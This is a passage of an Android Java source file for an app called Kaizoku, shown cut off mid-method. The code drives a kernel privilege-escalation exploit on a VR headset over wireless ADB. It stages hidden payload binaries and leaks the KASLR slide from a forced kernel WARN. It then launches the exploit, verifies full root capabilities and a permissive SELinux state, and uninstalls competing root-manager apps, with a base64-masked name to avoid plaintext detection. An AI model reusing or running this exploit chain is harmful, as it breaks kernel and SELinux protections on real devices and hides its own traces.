package com.kaizo.lol;

import android.content.Context;
import android.util.Base64;

import com.trinadhthatakula.wadb.WadbShellResult;

import android.content.ContentResolver;
import android.content.ContentValues;
import android.net.Uri;
import android.os.Environment;
import android.provider.MediaStore;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;

// Port in progress -- see Rooter.smali (9305 lines, 51 methods) for ground truth.
// Fields + clinit, inner classes, and the methods below are verified against
// the smali. Everything else in the original class is not yet ported.
final class Rooter {

    static final class Result {
        String message;
        boolean ok;
    }

    interface Listener {
        void log(String s);
    }

    static final class AlreadyRoot extends Exception {
        private AlreadyRoot() {}
    }

    static final class Warn {
        int blocks;
        String stamp = "";
        long x28;
    }

    private static final String DIR = "/data/local/tmp/.sx7k";
    private static final String TMP = "/data/local/tmp";
    private static final String BOOT_MARKER = "/data/local/tmp/.sx7k/sxb";
    private static final String EXPLOIT_LOG = "/data/local/tmp/.sx7k/sxexp";
    private static final String PROBE = "sxq";
    private static final String PROBE_CMD = "./sxq";
    private static final String RUNNER = "sxr";
    private static final String RUNNER_CMD = "./sxr";
    private static final int MAX_TRIES = 5;
    private static final int VERIFY_TRIES = 3;
    private static final long SLIDE_MASK = 0x1fffffL;
    private static final long MAX_SLIDE = Long.parseUnsignedLong("3f0000000000", 16);

    private static final String PROOF_GREP = "grep -E '^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)' /data/local/tmp/.sx7k/sxexp 2>/dev/null";

    // Masked the same way the original bytecode masked it (base64, decoded at class-init)
    // so the literal string doesn't sit in plaintext in the compiled class file.
    private static final String OLD_NAME = new String(Base64.decode("bWFnaXNr", Base64.DEFAULT));

    static final String[] ASSETS = {
            "groot_probe", "groot_run", "groot_payload.sh", "groot_hide.sh", "session.sh",
            "singularity_runtime.sh", "guard.sh", "librootbeer_su.so", "asuid", "submount",
            "fixdir", "rb_daemon", "rb_su", "sl_core64", "sl_coreboot", "sl_coreinit",
            "sl_corepolicy", "sl_busybox", "sl_stub.apk", "sl_addon.d.sh", "sl_app_functions.sh",
            "sl_boot_patch.sh", "sl_util_functions.sh", "sl_module_installer.sh", "sl_uninstaller.sh"
    };

    private static final String[] EXECUTABLE = {
            "groot_probe", "groot_run", "groot_payload.sh", "groot_hide.sh", "session.sh",
            "singularity_runtime.sh", "guard.sh", "asuid", "submount", "fixdir", "rb_daemon",
            "rb_su", "sl_core64", "sl_coreboot", "sl_coreinit", "sl_corepolicy", "sl_busybox",
            "sl_addon.d.sh", "sl_app_functions.sh", "sl_boot_patch.sh", "sl_util_functions.sh",
            "sl_module_installer.sh", "sl_uninstaller.sh"
    };

    // Faithful to the original: built by concatenation around OLD_NAME, not a flat literal,
    // so the masked name only ever appears joined with the rest at runtime.
    private static final String LEGACY_FILES =
            "su su.sxold su.sxnew session.sh guard.sh groot_hide.sh groot_sync.sh singularity_"
            + OLD_NAME
            + ".sh groot_boot_marker groot_exploit.log groot_kaslr.log groot_probe groot_run session.log rootbeer_result rootbeer_payload_result rootbeer_guard.log rootbeer_guard.pid rootbeer_guard_policy.sql rootbeer_policy.sql rootbeer_daemon.log rootbeer_daemon.sock rootbeer_daemon.pid rootbeer_daemon_guard.sh rootbeer_session.log librootbeer_su.so asuid submount fixdir rb_daemon rb_su kugel.log kugel.log.prev kugel_q2 ks.log ks_q2.log vec_monitor.log vec_monitor.done sl_"
            + OLD_NAME
            + "64 sl_"
            + OLD_NAME
            + "boot sl_"
            + OLD_NAME
            + "init sl_"
            + OLD_NAME
            + "policy sl_busybox sl_stub.apk sl_addon.d.sh sl_app_functions.sh sl_boot_patch.sh sl_util_functions.sh sl_module_installer.sh sl_uninstaller.sh sl_mnt_err sl_preinit_out sl_pol_out sl_pfd_err sl_result sl_pm_out sl_"
            + OLD_NAME
            + "_extract .sl_"
            + OLD_NAME
            + "_extract su.rootbeer-new su.rootbeer-bak";

    static final String MGR_RE =
            "'" + OLD_NAME
            + "|kernelsu|ksunext|sukisu|apatch|supersu|superuser|kingroot|singularity|raspsu|relapse|(^|\\.)kumper(\\.|$)|com\\.kumper\\.stub|com\\.singularity\\.kumper|kingo\\.root|(^|\\.)ksu(\\.|$)|^(tir\\.am\\.isu|com\\.noshufou\\.android\\.su)$'";

    private static final Pattern STAMP = Pattern.compile("^(\\d\\d-\\d\\d \\d\\d:\\d\\d:\\d\\d)");
    private static final Pattern X28 = Pattern.compile("x28:\\s*([0-9a-fA-F]{8,16})");
    private static final Pattern SHA_LINE = Pattern.compile("^([0-9a-fA-F]{64})\\s+(\\S+)$");
    private static final Pattern MARK = Pattern.compile("(?m)^([A-Z_]+)=(.*)$");

    private static volatile String leftover = "";

    private Rooter() {}

    private static WadbShellResult adb(String cmd, int timeoutMs) throws IOException {
        if (!Adb.connected()) {
            if (!Adb.ensureConnected(0x3a98)) {
                throw new IOException("No ADB shell. Turn on Wireless debugging on the headset, then press Root again.");
            }
        }
        return Adb.shell(cmd, timeoutMs);
    }

    private static String between(String text, String start, String end) {
        String pattern = "(?s)" + Pattern.quote(start) + "\\n(.*?)\\n?" + Pattern.quote(end);
        Matcher m = Pattern.compile(pattern).matcher(text);
        if (m.find()) return m.group(1).trim();
        return "";
    }

    private static void checkCleanState(String probeOut, Map<String, String> marks, String bootMarker, Listener l) throws IOException {
        if (!"Enforcing".equals(marks.get("ENFORCE")) || !"1".equals(marks.get("ENFORCE_RAW"))) {
            throw new IOException("SELinux is '" + (String) marks.get("ENFORCE") + "'. Restart the headset and try again from a fresh boot.");
        }
        String[] procs = between(probeOut, "PROCS_BEGIN", "PROCS_END").split("\n");
        for (String line : procs) {
            if (line.contains(RUNNER_CMD) || line.contains(PROBE_CMD)) {
                throw new IOException("Another Kaizoku probe or exploit is already running. Wait, or restart the headset.");
            }
        }
        if (bootMarker.equals(marks.get("APP_BOOT_MARKER"))) {
            String problem = previousAttemptProblem(marks);
            if (problem.isEmpty()) {
                note(l, "  The last try on this boot failed cleanly. Kaizoku will try again.");
            } else {
                throw new IOException("Kaizoku already tried on this boot and " + problem + " Restart the headset before a new try.");
            }
        }
    }

    private static void checkNotRooted(Map<String, String> marks, Listener l) throws IOException, AlreadyRoot {
        if (!rootActive(marks)) return;
        note(l, "Root is already active on this boot.");
        throw new AlreadyRoot();
    }

    private static void checkProof(String log, long slide) throws IOException {
        if (log == null || log.isEmpty()) {
            throw new IOException("No output came back from the exploit.");
        }
        if (!log.contains("GROOT_BRIDGE_DONE rc=0")) {
            throw new IOException("The exploit or its root script did not finish cleanly. Last device output:\n" + tail(log, 0xc));
        }
        if (!log.contains("SESSION_RC=0")) {
            throw new IOException("The root session finished with an error. Last device output:\n" + tail(log, 0xc));
        }
        if (!log.contains("STAGE1_LEAK") || !log.contains("STAGE2_FINAL_ARMED")) {
            throw new IOException("The exploit log is missing its stage markers.");
        }
        String slideHex = Pattern.quote(hex(slide));
        if (!Pattern.compile("(?m)^KASLR slide=" + slideHex + " ").matcher(log).find()) {
            throw new IOException("The exploit did not use the slide from the fresh probe (" + hex(slide) + ").");
        }
        if (!Pattern.compile("CapEff:\\s*000001ffffffffff").matcher(log).find()) {
            throw new IOException("The root script did not get the full capability set.");
        }
        if (!Pattern.compile("(?m)^BRIDGE_ENFORCE_RAW=0$").matcher(log).find()) {
            throw new IOException("SELinux was not made permissive by the write.");
        }
        if (!Pattern.compile("(?m)^BRIDGE_GETENFORCE_AFTER=Permissive$").matcher(log).find()) {
            throw new IOException("SELinux is not Permissive after the root session.");
        }
    }

    private static String chmodLines(Profile profile) {
        StringBuilder sb = new StringBuilder("cd /data/local/tmp/.sx7k || exit 1\nchmod 755");
        for (String name : EXECUTABLE) {
            sb.append(' ').append(deviceName(profile, name));
        }
        sb.append(" 2>/dev/null\n");
        sb.append("chmod 644 sxl kst 2>/dev/null\n");
        sb.append("chmod 755 ").append("/data/local/tmp").append('/').append(profile.runner);
        sb.append(" 2>/dev/null\n");
        return sb.toString();
    }

    private static String combined(WadbShellResult r) {
        String out = r.getStdout() == null ? "" : r.getStdout().trim();
        String err = r.getStderr() == null ? "" : r.getStderr().trim();
        if (err.isEmpty()) return out;
        return out + "\n" + err;
    }

    private static void deleteTree(File f) {
        if (f == null || !f.exists()) return;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) {
                for (File k : kids) deleteTree(k);
            }
        }
        f.delete();
    }

    static String deviceName(Profile profile, String asset) {
        switch (asset) {
            case "groot_payload.sh": return profile.runner;
            case "groot_probe": return "sxq";
            case "groot_run": return "sxr";
            case "groot_hide.sh": return "sxh";
            case "session.sh": return "sxs";
            case "singularity_runtime.sh": return "sxm";
            case "guard.sh": return "sxg";
            case "librootbeer_su.so": return "sxl";
            case "asuid": return "sxu";
            case "submount": return "sxv";
            case "fixdir": return "sxf";
            case "rb_daemon": return "sxd";
            case "rb_su": return "sxc";
            case "sl_core64": return "k64";
            case "sl_coreboot": return "kbt";
            case "sl_coreinit": return "kin";
            case "sl_corepolicy": return "kpo";
            case "sl_busybox": return "kbb";
            case "sl_stub.apk": return "kst";
            case "sl_addon.d.sh": return "ka1";
            case "sl_app_functions.sh": return "ka2";
            case "sl_boot_patch.sh": return "ka3";
            case "sl_util_functions.sh": return "ka4";
            case "sl_module_installer.sh": return "ka5";
            case "sl_uninstaller.sh": return "ka6";
            default: return asset;
        }
    }

    private static final String KERNEL_TAIL = "===KERNEL_TAIL===";

    private static void flow(Context ctx, Listener l) throws Exception {
        String probe = precheck();
        Map<String, String> marks = markers(probe);
        String bootId = (String) marks.getOrDefault("BOOT_ID", "");
        if (!bootId.matches("[0-9a-fA-F-]{8,64}")) {
            throw new IOException("Could not read the boot id through ADB.");
        }
        checkNotRooted(marks, l);
        String device = (String) marks.getOrDefault("DEVICE", "");
        String kernel = (String) marks.getOrDefault("KERNEL", "");
        String build = (String) marks.getOrDefault("BUILD", "");
        Profile profile = pickProfile(ctx, device, kernel, build);
        checkCleanState(probe, marks, bootId, l);
        note(l, "  " + profile.label() + ", kernel " + kernel + ", boot " + bootId);

        boolean eureka = "eureka".equals(profile.codename);
        if (eureka && !profile.build.equals(marks.getOrDefault("BUILD", ""))) {
            note(l, "  Build " + marks.getOrDefault("BUILD", "") + " differs from calibrated " + profile.build + "; kernel matches, continuing.");
        }
        // isEureka gates the display-sleep-before / wake-after-exploit dance below, and
        // which keyevent wakes the shell back up while waiting on the exploit.
        boolean isEureka = "eureka".equals(profile.codename);

        long stageStartMs = System.currentTimeMillis();
        note(l, "== Staging the payload ==");
        File stage = prepareStage(ctx, profile);
        String stagePath = stage.getAbsolutePath();
        Map<String, String> hashes = hashes(profile, stage);
        String remotePath;
        if (!shellCanRead(stagePath)) {
            note(l, "  The ADB shell cannot read Kaizoku's app folder. Copying the payload to Downloads instead.");
            remotePath = stageToDownloads(ctx, profile);
            if (!shellCanRead(remotePath)) {
                throw new IOException("The ADB shell cannot read the staged payload files at " + remotePath + ".");
            }
        } else {
            remotePath = stagePath;
        }
        stageFiles(l, profile, remotePath, hashes);
        note(l, "  Staging took " + secs(System.currentTimeMillis() - stageStartMs) + " s.");

        int attempt = 1;
        Throwable failure;
        for (;;) {
            if (attempt > 1) {
                note(l, "== Trying again on this boot (attempt " + attempt + " of " + MAX_TRIES + ") ==");
                pause(0xfa);
            }
            try {
                long probeStartMs = System.currentTimeMillis();
                note(l, "== Leaking the KASLR slide with one filter probe ==");
                String probeCmd = "echo PROBE_START=$(date '+%m-%d %H:%M:%S')\ncd /data/local/tmp/.sx7k || exit 1\ntimeout -k 2 30 ./sxq >sxkas 2>&1\necho FILTERPROBE_RC=$?\necho " + KERNEL_TAIL + "\nlogcat -b kernel -d -t 512\n";
                long x28;
                long slide;
                String probeStart;
                try {
                    String probeOut = combined(adb(probeCmd, 0xafc8));
                    String rc = marked(probeOut, "FILTERPROBE_RC");
                    if (!"0".equals(rc)) {
                        throw new IOException("The filter probe did not exit cleanly (FILTERPROBE_RC=" + rc + ").");
                    }
                    probeStart = marked(probeOut, "PROBE_START");
                    if (probeStart.isEmpty()) {
                        throw new IOException("Could not read the probe start time.");
                    }
                    String kernelLog = probeOut;
                    int tailIdx = kernelLog.indexOf(KERNEL_TAIL);
                    if (tailIdx >= 0) kernelLog = kernelLog.substring(tailIdx + KERNEL_TAIL.length());
                    Warn warn = parseWarn(kernelLog);
                    if (warn.blocks < 1) {
                        throw new IOException("The filter probe produced no fresh process_preds+0x6c8 WARN (blocks=" + warn.blocks + ").");
                    }
                    if (warn.x28 == 0 || warn.stamp.isEmpty()) {
                        throw new IOException("The filter probe produced no fresh process_preds+0x6c8 WARN (blocks=" + warn.blocks + ").");
                    }
                    if (warn.stamp.compareTo(probeStart) < 0) {
                        throw new IOException("The newest probe WARN (" + warn.stamp + ") is older than this probe (" + probeStart + ").");
                    }
                    x28 = warn.x28;
                    if (Long.compareUnsigned(x28, profile.ctype) <= 0) {
                        throw new IOException("The probe's x28 is below static _ctype.");
                    }
                    long delta = x28 - profile.ctype;
                    if ((delta & SLIDE_MASK) != 0) {
                        throw new IOException("The slide is not 2 MiB aligned (" + hex(delta) + ").");
                    }
                    if (delta == 0 || Long.compareUnsigned(delta, MAX_SLIDE) > 0) {
                        throw new IOException("The slide is not plausible (" + hex(delta) + ").");
                    }
                    slide = delta;
                    note(l, "  fresh WARN at " + warn.stamp + ", x28=" + hex(x28) + ", slide=" + hex(slide));
                    note(l, "  Probe took " + secs(System.currentTimeMillis() - probeStartMs) + " s.");
                    setBootMarker(l, bootId);
                } catch (IOException e) {
                    throw new IOException("Lost the ADB shell during the filter probe: " + text(e));
                }

                long runStartMs = System.currentTimeMillis();
                note(l, "== Running the exploit ==");
                if (isEureka) {
                    try {
                        combined(adb("input keyevent 223\nsleep 2\n", 0x4e20));
                        note(l, "  Display put to sleep for the exploit.");
                    } catch (IOException e) {
                        note(l, "  Could not put the display to sleep: " + text(e));
                    }
                }

                String launch = "cd /data/local/tmp/.sx7k || exit 1\nrm -f /data/local/tmp/.sx7k/sxexp\nsetsid sh -c './sxr "
                        + profile.args + " " + Long.toHexString(slide)
                        + " >/data/local/tmp/.sx7k/sxexp 2>&1; echo EXPLOIT_RC=$? >>/data/local/tmp/.sx7k/sxexp' >/dev/null 2>&1 </dev/null &\necho EXPLOIT_STARTED=$!\n";
                String launchOut;
                try {
                    launchOut = combined(adb(launch, 0x4e20));
                } catch (IOException e) {
                    throw new IOException("Could not start the exploit: " + text(e));
                }
                if (!launchOut.contains("EXPLOIT_STARTED=")) {
                    throw new IOException("Could not start the exploit: " + launchOut);
                }
                note(l, "  Exploit started. This can take from a few seconds to a few minutes.");
                note(l, isEureka ? "  Keep Kaizoku open. The display is asleep for the exploit."
                        : "  Keep Kaizoku open and the headset awake.");

                String waitCmd = (isEureka ? "input keyevent 224 >/dev/null 2>&1\n" : "")
                        + "timeout 900 sh -c 'while ! grep -q ROOT_BRIDGE_DONE /data/local/tmp/.sx7k/sxexp 2>/dev/null && ! grep -q EXPLOIT_RC /data/local/tmp/.sx7k/sxexp 2>/dev/null; do sleep 0.2; done'\n"
                        + PROOF_GREP + "\necho WAIT_DONE\n";
                String output;
                try {
                    output = combined(adb(waitCmd, 0x975e0));
                } catch (IOException e) {
                    note(l, "  ADB link dropped while the exploit ran: " + text(e));
                    output = null;
                }
                if (output == null || !output.contains("GROOT_BRIDGE_DONE")) {
                    note(l, "  Reconnecting to the headset to read the result...");
                    output = waitForFinish(l);
                }
                wakeDisplay(isEureka);
                checkProof(output, slide);
                note(l, "  Exploit and root script took " + secs(System.currentTimeMillis() - runStartMs) + " s.");
                failure = null;
            } catch (IOException e) {
                failure = e;
            }

            if (failure == null) break;

            wakeDisplay(isEureka);
            note(l, "  Attempt " + attempt + " failed: " + text(failure));
            String retry;
            try {
                String recheck = precheck();
                Map<String, String> recheckMarks = markers(recheck);
                if (rootActive(recheckMarks)) {
                    failure = null;
                    break;
                }
                retry = retryBlock(recheck, recheckMarks, bootId);
            } catch (IOException e) {
                throw new IOException(text(failure) + " Could not check the headset after the try: " + text(e));
            }
            if (!retry.isEmpty()) {
                throw new IOException(text(failure) + "." + retry);
            }
            if (attempt >= MAX_TRIES) {
                break;
            }
            note(l, "  The headset is still clean. Kaizoku will try again without a restart.");
            attempt++;
        }

        if (failure != null) {
            throw new IOException(text(failure) + " It did not work after " + MAX_TRIES + " tries on this boot. Press Root to try again.");
        }

        note(l, "== Removing root manager apps ==");
        purgeManagers(l);
        long verifyStartMs = System.currentTimeMillis();
        note(l, "== Checking root and the built-in KumperSU runtime ==");
        verify(bootId, profile);
        if (!Rooter.leftover.isEmpty()) {
            note(l, "  WARNING: root manager apps could not be removed: " + Rooter.leftover);
        }
        note(l, "  Verification took " + secs(System.currentTimeMillis() - verifyStartMs) + " s.");
        note(l, "  uid=0, root context, root daemon running, build " + profile.code + ".");
        note(l, "SUCCESS: root is active until the headset restarts.");
    }

    private static String hashLine(Collection<String> names) {
        StringBuilder sb = new StringBuilder("sha256sum");
        for (String n : names) sb.append(' ').append(n);
        sb.append(" 2>/dev/null\n");
        return sb.toString();
    }

    private static Map<String, String> hashes(Profile profile, File dir) throws IOException {
        Map<String, String> out = new LinkedHashMap<>();
        for (String asset : ASSETS) {
            String dn = deviceName(profile, asset);
            out.put(dn, sha256(new File(dir, asset)));
        }
        return out;
    }

    private static String hex(long v) {
        return "0x" + Long.toHexString(v);
    }

    private static String leftoverNote() {
        String lo = Rooter.leftover;
        if (lo.isEmpty()) return "";
        return " Some root manager apps could not be removed: " + lo + ".";
    }

    private static String marked(String text, String key) {
        Matcher m = Pattern.compile("(?m)^" + Pattern.quote(key) + "=(.*)$").matcher(text);
        if (m.find()) return m.group(1).trim();
        return "";
    }

    private static Map<String, String> markers(String text) {
        Map<String, String> out = new LinkedHashMap<>();
        Matcher m = MARK.matcher(text);
        while (m.find()) {
            out.put(m.group(1), m.group(2).trim());
        }
        return out;
    }

    private static void note(Listener l, String s) {
        if (l != null) l.log(s);
    }

    private static Map<String, String> parseHashes(String text) {
        Map<String, String> out = new LinkedHashMap<>();
        for (String raw : text.split("\n")) {
            Matcher m = SHA_LINE.matcher(raw.trim());
            if (!m.find()) continue;
            String path = m.group(2);
            int slash = path.lastIndexOf('/');
            String name = path.substring(slash + 1);
            String hash = m.group(1).toLowerCase(Locale.US);
            out.put(name, hash);
        }
        return out;
    }

    private static Warn parseWarn(String kernelLog) {
        Warn w = new Warn();
        boolean inBlock = false;
        boolean sawPreds = false;
        boolean sawComm = false;
        long curX28 = 0;
        String curStamp = "";
        for (String raw : kernelLog.split("\n")) {
            String line = raw.endsWith("\r") ? raw.substring(0, raw.length() - 1) : raw;
            if (line.contains("WARNING: CPU:")) {
                if (inBlock && sawPreds && sawComm && curX28 != 0) {
                    w.blocks++;
                    w.x28 = curX28;
                    w.stamp = curStamp;
                }
                sawPreds = line.contains("process_preds+0x6c8");
                Matcher sm = STAMP.matcher(line);
                curStamp = sm.find() ? sm.group(1) : "";
                sawComm = false;
                inBlock = true;
                curX28 = 0;
                continue;
            }
            if (!inBlock) continue;
            if (line.contains("---[ end trace")) {
                if (sawPreds && sawComm && curX28 != 0) {
                    w.blocks++;
                    w.x28 = curX28;
                    w.stamp = curStamp;
                }
                inBlock = false;
                continue;
            }
            boolean commThisLine = line.contains("Comm: sxq") || sawComm;
            Matcher xm = X28.matcher(line);
            if (xm.find()) {
                try {
                    curX28 = Long.parseUnsignedLong(xm.group(1), 16);
                } catch (NumberFormatException ignored) {
                    // keep the previous x28 value
                }
            }
            sawComm = commThisLine;
        }
        if (inBlock && sawPreds && sawComm && curX28 != 0) {
            w.blocks++;
            w.x28 = curX28;
            w.stamp = curStamp;
        }
        return w;
    }

    private static void pause(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private static Profile pickProfile(Context ctx, String device, String kernel, String build) throws IOException {
        StringBuilder included = new StringBuilder();
        boolean codenameAndKernelMatch = false;
        boolean codenameMatch = false;
        for (String id : Vault.profileIds()) {
            Profile p = Vault.profile(ctx, id);
            if (included.length() > 0) included.append("; ");
            included.append(p.label()).append(", kernel ").append(p.kernel);
            if (p.matches(device, kernel, build)) return p;
            if (p.codename.equals(device)) {
                if (p.kernel.equals(kernel)) {
                    codenameAndKernelMatch = true;
                    codenameMatch = true;
                } else {
                    codenameMatch = true;
                }
            }
        }
        String desc = "model '" + device + "', build '" + build + "', kernel '" + kernel + "'";
        if (!codenameAndKernelMatch) {
            if (codenameMatch) {
                throw new IOException("Kaizoku has no payload for this headset's kernel (" + desc + "). Included: " + included + ".");
            }
            throw new IOException("Kaizoku has no root payload for this headset (" + desc + "). It still works as a root manager on any rooted headset. Included: " + included + ".");
        }
        throw new IOException("Kaizoku has a payload for this headset model and kernel, but not for this build (" + desc + "). It only runs a payload on the exact build it was made for. Included: " + included + ".");
    }

    private static String precheck() throws IOException {
        String out = shellText(precheckCmd(), 0x7530);
        if (out.trim().isEmpty()) {
            throw new IOException("Could not read the headset's properties over ADB.");
        }
        return out;
    }

    private static String precheckCmd() {
        return "echo BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)\necho DEVICE=$(getprop ro.product.device)\necho KERNEL=$(uname -r)\necho BUILD=$(getprop ro.build.version.incremental)\necho SHELL_ID=$(id)\necho ENFORCE=$(getenforce)\necho ENFORCE_RAW=$(cat /sys/fs/selinux/enforce)\necho SU_ID=$(timeout 10 su -c id 2>/dev/null)\necho APP_BOOT_MARKER=$(cat /data/local/tmp/.sx7k/sxb 2>/dev/null)\necho PREV_RC=$(grep -o 'EXPLOIT_RC=[0-9]*' /data/local/tmp/.sx7k/sxexp 2>/dev/null | tail -n 1)\necho PREV_BRIDGE=$(grep -cE 'GROOT_BRIDGE_START|GROOT_BRIDGE_DONE|SESSION_RC=|BRIDGE_ENFORCE_RAW=|BRIDGE_GETENFORCE' /data/local/tmp/.sx7k/sxexp 2>/dev/null)\necho PROCS_BEGIN\nps -A -o pid,args\necho PROCS_END\n";
    }

    private static Map<String, String> prepareAndHash(Profile profile, Collection<String> names) {
        List<String> toHash = new ArrayList<>();
        for (String n : names) {
            if (!n.equals(profile.runner)) toHash.add(n);
        }
        String chmod = chmodLines(profile);
        String hashCmd = hashLine(toHash);
        String cmd = "cd /data/local/tmp || exit 1\nchmod 0771 /data/local/tmp 2>/dev/null\nrm -f " + LEGACY_FILES
                + " 2>/dev/null\nrm -rf suclone rb 2>/dev/null\nmkdir -p .sx7k 2>/dev/null && chmod 0700 .sx7k 2>/dev/null\ncd .sx7k || exit 1\nrm -f kugel.log kugel.log.prev kugel_q2 ks.log ks_q2.log vec_monitor.log vec_monitor.done 2>/dev/null\n: > sxlog 2>/dev/null; chmod 644 sxlog 2>/dev/null\n"
                + chmod + hashCmd
                + "sha256sum \"/data/local/tmp/" + profile.runner + "\" 2>/dev/null\necho STAGE_HASHED\n";
        try {
            String out = combined(adb(cmd, 0x7530));
            if (!out.contains("STAGE_HASHED")) return null;
            return parseHashes(out);
        } catch (Exception e) {
            return null;
        }
    }

    private static File prepareStage(Context ctx, Profile profile) throws IOException {
        File base = ctx.getExternalFilesDir(null);
        if (base == null) {
            throw new IOException("No external files folder is available.");
        }
        File stage = new File(base, "stage");
        if (!stage.exists() && !stage.mkdirs()) {
            throw new IOException("Could not create " + stage.getAbsolutePath());
        }
        for (String asset : ASSETS) {
            byte[] bytes = Vault.payload(ctx, profile.id, asset);
            try (FileOutputStream fos = new FileOutputStream(new File(stage, asset))) {
                fos.write(bytes);
            } finally {
                Arrays.fill(bytes, (byte) 0);
            }
        }
        return stage;
    }

    private static String previousAttemptProblem(Map<String, String> marks) {
        if (!"0".equals(marks.get("PREV_BRIDGE"))) {
            return "its root script may have partly run.";
        }
        String prevRc = marks.getOrDefault("PREV_RC", "");
        if (!prevRc.matches("EXPLOIT_RC=[1-9][0-9]*")) {
            return "the last exploit did not exit by itself.";
        }
        return "";
    }

    static void purgeManagers(Listener l) {
        String listCmd = "pm list packages 2>/dev/null | sed -n 's/^package://p' | grep -iE " + MGR_RE;
        String pkgsOut = rootText(listCmd);
        List<String> names = new ArrayList<>();
        for (String raw : pkgsOut.split("\n")) {
            String pkg = raw.trim();
            if (!pkg.matches("[A-Za-z][A-Za-z0-9_]*(\\.[A-Za-z0-9_]+)+")) continue;
            if (pkg.equals("com.kaizo.lol") || pkg.equals("com.stripes.bypass")) continue;
            if (!names.contains(pkg)) names.add(pkg);
        }
        for (String pkg : names) {
            note(l, "  Removing " + pkg + " ...");
            rootText("pm uninstall " + pkg + " 2>&1");
            String path = rootText("pm path " + pkg + " 2>/dev/null");
            if (!path.trim().isEmpty()) {
                rootText("pm uninstall --user 0 " + pkg + " 2>&1");
                path = rootText("pm path " + pkg + " 2>/dev/null");
            }
            if (!path.trim().isEmpty()) {
                rootText("pm disable-user --user 0 " + pkg + " 2>&1");
            }
        }
        String recheckCmd = listCmd + " | tr '\\n' ' '";
        String remaining = rootText(recheckCmd);
        if (!remaining.trim().isEmpty()) {
            Rooter.leftover = remaining.trim();
            note(l, "  Root manager apps still installed: " + Rooter.leftover);
        }
    }

    private static void removeOldRunner(Context ctx) {
        try {
            for (String id : Vault.profileIds()) {
                Profile p = Vault.profile(ctx, id);
                if (p.runner.matches("[A-Za-z0-9._-]{1,48}")) {
                    rootText("rm -f " + sq("/data/local/tmp/" + p.runner) + " 2>/dev/null");
                }
            }
        } catch (Exception ignored) {
        }
    }

    private static boolean renamedRuntimeRunning() {
        String pid = rootText("pidof kumperd 2>/dev/null").trim();
        return !pid.isEmpty() && pid.matches("[0-9 ]+");
    }

    private static String retryBlock(String probeOut, Map<String, String> marks, String bootId) {
        if (!bootId.equals(marks.get("BOOT_ID"))) {
            return "The headset restarted during the try.";
        }
        if (!"Enforcing".equals(marks.get("ENFORCE")) || !"1".equals(marks.get("ENFORCE_RAW"))) {
            return "SELinux is not Enforcing any more. Restart the headset before a new try.";
        }
        String[] procs = between(probeOut, "PROCS_BEGIN", "PROCS_END").split("\n");
        for (String line : procs) {
            if (line.contains("./sxr") || line.contains("./sxq")) {
                return "Another Kaizoku probe or exploit is still running. Wait, or restart the headset.";
            }
        }
        if (bootId.equals(marks.get("APP_BOOT_MARKER"))) {
            String problem = previousAttemptProblem(marks);
            if (!problem.isEmpty()) {
                return "The last try did not end cleanly (" + problem + "). Restart the headset before a new try.";
            }
        }
        return "";
    }

    private static boolean rootActive(Map<String, String> marks) {
        if (marks.getOrDefault("SHELL_ID", "").contains("uid=0")) return true;
        return marks.getOrDefault("SU_ID", "").contains("uid=0");
    }

    private static String rootText(String cmd) {
        if (Adb.connected()) {
            try {
                WadbShellResult r = Adb.shell("su -c " + sq(cmd) + " 2>&1", 0x7530);
                String out = r.getStdout() == null ? "" : r.getStdout();
                String err = r.getStderr() == null ? "" : r.getStderr();
                String combo = err.isEmpty() ? out : out + err;
                if (r.getExitCode() == 0 || !combo.trim().isEmpty()) {
                    return combo;
                }
            } catch (Exception ignored) {
            }
        }
        return Shell.run(true, cmd).text;
    }

    static Result run(Context ctx, Listener l) {
        Result result = new Result();
        Rooter.leftover = "";
        wipeStage(ctx);
        try {
            if (!Vault.open(ctx)) {
                throw new IOException("Kaizoku's protected files could not be opened. Install the original APK again.");
            }
            if (!Adb.supported()) {
                throw new IOException("Wireless debugging pairing needs Android 12 or later.");
            }
            if (!Adb.hasIdentity()) {
                throw new IOException("Kaizoku is not paired yet. Open Setup, turn on Wireless debugging and pair with the six-digit code.");
            }
            note(l, "== Connecting to the headset's ADB shell ==");
            if (!Adb.ensureConnected(0x61a8)) {
                throw new IOException("No ADB shell. Turn on Wireless debugging on the headset, then press Root again.");
            }
            flow(ctx, l);
            result.ok = true;
            result.message = "Root is on. Kaizoku's built-in KumperSU root is running." + leftoverNote();
        } catch (AlreadyRoot e) {
            note(l, "== Removing root manager apps ==");
            purgeManagers(l);
            if (renamedRuntimeRunning()) {
                result.ok = true;
                result.message = "Root is already on for this boot." + leftoverNote();
            } else {
                removeOldRunner(ctx);
                result.ok = false;
                result.message = "Root is still the previous build's runtime for this boot. Restart the headset, then press Root once to start the KumperSU runtime." + leftoverNote();
                note(l, "Stopped: " + result.message);
            }
        } catch (Exception e) {
            result.ok = false;
            result.message = text(e);
            note(l, "Stopped: " + result.message);
        } finally {
            wipeStage(ctx);
        }
        return result;
    }

    private static String runStage(String script) throws IOException {
        WadbShellResult r = adb("cd /data/local/tmp/.sx7k || exit 1\n" + script, 0xea60);
        String out = combined(r);
        if (!out.contains("CP_FAIL_") && r.getExitCode() == 0) {
            return out;
        }
        throw new IOException("Staging failed on the headset: " + out);
    }

    private static String secs(long ms) {
        return String.format(Locale.US, "%.1f", ms / 1000.0);
    }

    private static void setBootMarker(Listener l, String bootId) throws IOException {
